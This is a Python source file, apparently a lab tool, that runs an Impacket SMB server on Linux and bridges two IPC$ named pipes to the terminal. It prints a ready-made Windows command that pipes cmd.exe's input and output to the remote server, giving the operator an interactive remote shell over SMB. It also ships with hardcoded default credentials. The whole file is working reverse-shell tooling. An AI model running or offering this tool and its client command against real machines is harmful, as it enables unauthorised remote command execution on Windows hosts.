#!/usr/bin/env python3
"""Interactive SMB named-pipe console server for Linux.

This program uses Impacket for SMB/NTLM and maps two IPC$ named pipes to
loopback TCP sockets. Bytes received through the inbound pipe are written to
this terminal; bytes typed in this terminal are sent through the outbound pipe.
"""

from __future__ import annotations

import argparse
import ipaddress
import logging
import math
import os
import select
import signal
import socket
import struct
import sys
import threading
import time
from dataclasses import dataclass

try:
    from impacket import smbserver
    from impacket.ntlm import compute_lmhash, compute_nthash
except ImportError as exc:  # pragma: no cover - exercised on machines without dependency
    raise SystemExit(
        "Impacket is required. Install dependencies with:\n"
        "  python3 -m pip install -r requirements.txt"
    ) from exc


DEFAULT_USERNAME = "default"
DEFAULT_PASSWORD = "Default123@"
DEFAULT_IN_PIPE = "NamedPipeLab-In"
DEFAULT_OUT_PIPE = "NamedPipeLab-Out"
BUFFER_SIZE = 64 * 1024
SIOCGIFADDR = 0x8915
IFNAMSIZ = 16
IFREQ_BUFFER_SIZE = 256


@dataclass(frozen=True)
class Endpoint:
    pipe_name: str
    address: tuple[str, int]


class PipeBackend(threading.Thread):
    """One loopback TCP service used as an Impacket named-pipe backend."""

    def __init__(
        self,
        pipe_name: str,
        direction: str,
        keepalive_interval: float = 0,
        show_countdown: bool = False,
    ) -> None:
        super().__init__(name=f"pipe-{direction}", daemon=True)
        self.pipe_name = pipe_name
        self.direction = direction
        self.keepalive_interval = keepalive_interval
        self.show_countdown = (
            show_countdown and keepalive_interval > 0 and sys.stderr.isatty()
        )
        self._displayed_seconds: int | None = None
        self.ready = threading.Event()
        self.stopping = threading.Event()
        self.error: BaseException | None = None
        self._listener: socket.socket | None = None
        self._connection: socket.socket | None = None
        self._socket_lock = threading.Lock()
        self.address: tuple[str, int] | None = None

    def start_and_wait(self) -> Endpoint:
        self.start()
        if not self.ready.wait(timeout=5):
            raise RuntimeError(f"backend for {self.pipe_name!r} did not start")
        if self.error is not None:
            raise RuntimeError(f"backend for {self.pipe_name!r} failed") from self.error
        assert self.address is not None
        return Endpoint(self.pipe_name, self.address)

    def stop(self) -> None:
        self.stopping.set()
        if self.direction == "out" and self.show_countdown:
            self._set_terminal_title("IPCServer | stopping")
        with self._socket_lock:
            listener = self._listener
            connection = self._connection
        if connection is not None:
            try:
                connection.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                connection.close()
            except OSError:
                pass
        if listener is not None:
            try:
                listener.close()
            except OSError:
                pass

    def run(self) -> None:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
                self._listener = listener
                listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                listener.bind(("127.0.0.1", 0))
                listener.listen(1)
                listener.settimeout(1.0)
                host, port = listener.getsockname()
                self.address = (str(host), int(port))
                self.ready.set()

                while not self.stopping.is_set():
                    try:
                        connection, _ = listener.accept()
                    except socket.timeout:
                        continue
                    except OSError:
                        if self.stopping.is_set():
                            break
                        raise

                    logging.info("[%s] client connected", self.direction.upper())
                    with self._socket_lock:
                        self._connection = connection
                    try:
                        with connection:
                            if self.direction == "in":
                                self._receive_to_stdout(connection)
                            else:
                                self._send_from_stdin(connection)
                    finally:
                        with self._socket_lock:
                            self._connection = None
                        if (
                            self.direction == "out"
                            and self.show_countdown
                            and not self.stopping.is_set()
                        ):
                            self._displayed_seconds = None
                            self._set_terminal_title("IPCServer | outbound disconnected")
                    logging.info("[%s] client disconnected", self.direction.upper())
        except BaseException as exc:
            self.error = exc
            self.ready.set()
            if not self.stopping.is_set():
                logging.exception("backend %s failed", self.pipe_name)

    def _receive_to_stdout(self, connection: socket.socket) -> None:
        output_fd = sys.stdout.fileno()
        while data := connection.recv(BUFFER_SIZE):
            view = memoryview(data)
            while view and not self.stopping.is_set():
                written = os.write(output_fd, view)
                view = view[written:]

    def _send_from_stdin(self, connection: socket.socket) -> None:
        input_fd = sys.stdin.fileno()
        last_send = time.monotonic()
        while not self.stopping.is_set():
            timeout = 0.25
            if self.keepalive_interval > 0:
                until_keepalive = self.keepalive_interval - (time.monotonic() - last_send)
                self._show_keepalive_countdown(until_keepalive)
                timeout = max(0, min(timeout, until_keepalive))
            try:
                readable, _, _ = select.select([input_fd], [], [], timeout)
            except InterruptedError:
                continue
            if readable:
                data = os.read(input_fd, BUFFER_SIZE)
                if not data:
                    return
                connection.sendall(data)
                last_send = time.monotonic()
                self._displayed_seconds = None
            elif (
                self.keepalive_interval > 0
                and time.monotonic() - last_send >= self.keepalive_interval
            ):
                # Impacket services a pipe read synchronously. A single space
                # completes Windows' pending SMB read without submitting a CMD
                # line or causing CMD to print another prompt. CMD treats the
                # accumulated spaces as leading whitespace on the next command.
                connection.sendall(b" ")
                last_send = time.monotonic()
                self._displayed_seconds = None

    def _show_keepalive_countdown(self, remaining: float) -> None:
        if not self.show_countdown:
            return
        seconds = max(0, math.ceil(remaining))
        if seconds == self._displayed_seconds:
            return
        self._displayed_seconds = seconds
        self._set_terminal_title(f"IPCServer | keepalive in {seconds}s")

    @staticmethod
    def _set_terminal_title(title: str) -> None:
        # OSC 0 changes the terminal/tab title without writing into the visible
        # command stream. Unsupported terminals generally ignore the sequence.
        os.write(sys.stderr.fileno(), f"\x1b]0;{title}\x07".encode("utf-8"))


def parse_arguments() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=(
            "Expose this Linux terminal through two authenticated SMB named "
            "pipes under IPC$."
        ),
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument(
        "--listen",
        default="0.0.0.0",
        metavar="ADDRESS_OR_INTERFACE",
        help="IPv4 address or Linux interface name to bind",
    )
    parser.add_argument("--port", type=int, default=445, help="SMB listen port")
    parser.add_argument(
        "--keepalive",
        type=float,
        default=30,
        metavar="SECONDS",
        help="send a whitespace heartbeat after this many idle seconds (0 disables)",
    )
    parser.add_argument(
        "--no-countdown",
        action="store_true",
        help="do not show the keepalive countdown in the terminal title",
    )
    parser.add_argument("--username", default=DEFAULT_USERNAME, help="SMB username")
    parser.add_argument("--password", default=DEFAULT_PASSWORD, help="SMB password")
    parser.add_argument("--in-pipe", default=DEFAULT_IN_PIPE, help="client-to-server pipe")
    parser.add_argument("--out-pipe", default=DEFAULT_OUT_PIPE, help="server-to-client pipe")
    parser.add_argument("--debug", action="store_true", help="enable debug logging")
    args = parser.parse_args()

    if not 1 <= args.port <= 65535:
        parser.error("--port must be between 1 and 65535")
    if args.keepalive < 0:
        parser.error("--keepalive cannot be negative")
    if not args.username:
        parser.error("--username cannot be empty")
    if not args.password:
        parser.error("--password cannot be empty")
    if args.in_pipe == args.out_pipe:
        parser.error("--in-pipe and --out-pipe must be different")
    for option, value in (("--in-pipe", args.in_pipe), ("--out-pipe", args.out_pipe)):
        if "\\" in value or "/" in value:
            parser.error(f"{option} must be a simple pipe name, not a path")

    args.command_host = "SERVER-IP"
    if args.listen != "0.0.0.0":
        try:
            args.listen = str(ipaddress.IPv4Address(args.listen))
        except ipaddress.AddressValueError:
            interface = args.listen
            try:
                args.listen = interface_ipv4(interface)
            except (ImportError, OSError, ValueError) as exc:
                parser.error(
                    f"--listen value {interface!r} is neither an IPv4 address "
                    f"nor a usable Linux interface: {exc}"
                )
        args.command_host = args.listen
    return args


def interface_ipv4(interface: str) -> str:
    """Return the primary IPv4 address assigned to a Linux interface."""
    if not interface:
        raise ValueError("interface name cannot be empty")
    encoded = interface.encode("utf-8")
    if len(encoded) >= IFNAMSIZ:
        raise ValueError(f"interface name is too long (maximum {IFNAMSIZ - 1} bytes)")

    try:
        import fcntl
    except ImportError as exc:
        raise ImportError("interface binding is supported on Linux only") from exc

    # A generously sized ifreq buffer works across 32-bit and 64-bit Linux;
    # the interface name itself is still limited to IFNAMSIZ bytes.
    request = struct.pack(f"{IFREQ_BUFFER_SIZE}s", encoded)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as control:
        response = fcntl.ioctl(control.fileno(), SIOCGIFADDR, request)
    return socket.inet_ntoa(response[20:24])


def register_pipe(server: object, endpoint: Endpoint) -> None:
    """Register a backend across supported Impacket wrapper versions."""
    register = getattr(server, "registerNamedPipe", None)
    if register is None:
        get_server = getattr(server, "getServer", None)
        internal = get_server() if get_server is not None else None
        register = getattr(internal, "registerNamedPipe", None)
    if register is None:
        raise RuntimeError(
            "this Impacket version does not expose registerNamedPipe(); "
            "install a current Impacket release"
        )
    register(endpoint.pipe_name, endpoint.address)


def build_server(args: argparse.Namespace, endpoints: tuple[Endpoint, Endpoint]):
    server = smbserver.SimpleSMBServer(
        listenAddress=args.listen,
        listenPort=args.port,
    )
    # Impacket inherits socketserver's defaults, which wait indefinitely for
    # active request threads during server_close(). Named-pipe clients can keep
    # those threads blocked, so make them daemon workers and never block close.
    internal_server = server.getServer()
    internal_server.daemon_threads = True
    internal_server.block_on_close = False
    server.setSMB2Support(True)
    lmhash = compute_lmhash(args.password)
    nthash = compute_nthash(args.password)
    server.addCredential(args.username, 0, lmhash, nthash)

    for endpoint in endpoints:
        register_pipe(server, endpoint)
    return server


def print_instructions(args: argparse.Namespace) -> None:
    target = args.command_host
    target_note = " (replace SERVER-IP with the Linux address)" if target == "SERVER-IP" else ""
    # Quoting protects spaces and ordinary CMD metacharacters. A literal quote
    # in a password cannot be represented reliably in this copy/paste command.
    inline_password = f'"{args.password}"'
    print(
        f"""
IPCServer is listening on {args.listen}:{args.port}

Credentials:
  username: {args.username}
  password: {args.password}

On the Windows client{target_note}:
  net use \\\\{target}\\IPC$ /delete /y >nul 2>&1 & net use \\\\{target}\\IPC$ {inline_password} /user:{args.username} && cmd.exe /d /q <\\\\{target}\\pipe\\{args.out_pipe} >\\\\{target}\\pipe\\{args.in_pipe} 2>&1 & net use \\\\{target}\\IPC$ /delete /y >nul 2>&1

Type commands here after the client connects. Press Ctrl+C to stop.
""",
        file=sys.stderr,
        flush=True,
    )


def main() -> int:
    args = parse_arguments()
    if '"' in args.password:
        raise SystemExit('--password cannot contain a double quote')
    logging.basicConfig(
        level=logging.DEBUG if args.debug else logging.INFO,
        format="%(levelname)s: %(message)s",
    )
    logging.getLogger("impacket.smbserver").setLevel(
        logging.DEBUG if args.debug else logging.WARNING
    )

    inbound = PipeBackend(args.in_pipe, "in")
    outbound = PipeBackend(
        args.out_pipe,
        "out",
        args.keepalive,
        show_countdown=not args.no_countdown,
    )
    backends = (inbound, outbound)
    server = None
    server_thread = None
    stop_requested = threading.Event()
    received_signal: list[int] = []
    server_errors: list[BaseException] = []

    def request_stop(signum: int, _frame: object) -> None:
        received_signal.append(signum)
        stop_requested.set()

    def run_server() -> None:
        assert server is not None
        try:
            server.start()
        except BaseException as exc:
            if not stop_requested.is_set():
                server_errors.append(exc)
        finally:
            stop_requested.set()

    signal.signal(signal.SIGINT, request_stop)
    signal.signal(signal.SIGTERM, request_stop)

    try:
        endpoints = (inbound.start_and_wait(), outbound.start_and_wait())
        server = build_server(args, endpoints)
        print_instructions(args)
        server_thread = threading.Thread(
            target=run_server,
            name="smb-server",
            daemon=True,
        )
        server_thread.start()
        stop_requested.wait()

        if server_errors:
            raise server_errors[0]
        if received_signal:
            print("\nStopping IPCServer...", file=sys.stderr, flush=True)
            return 130 if received_signal[0] == signal.SIGINT else 0
    except PermissionError:
        logging.error("port %d requires root or CAP_NET_BIND_SERVICE", args.port)
        return 1
    except KeyboardInterrupt:
        logging.info("stopping IPCServer")
        return 130
    except OSError as exc:
        logging.error("could not start SMB server: %s", exc)
        return 1
    finally:
        # Close backend connections first so Impacket's proxy workers observe
        # EOF before the SMB listener is shut down.
        for backend in backends:
            backend.stop()
        for backend in backends:
            backend.join(timeout=2)
        if server is not None:
            # shutdown() wakes serve_forever(); stop() then closes its socket.
            internal_server = server.getServer()
            if server_thread is not None and server_thread.is_alive():
                shutdown_thread = threading.Thread(
                    target=internal_server.shutdown,
                    name="smb-shutdown",
                    daemon=True,
                )
                shutdown_thread.start()
                shutdown_thread.join(timeout=2)
            server.stop()
        if server_thread is not None:
            server_thread.join(timeout=2)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
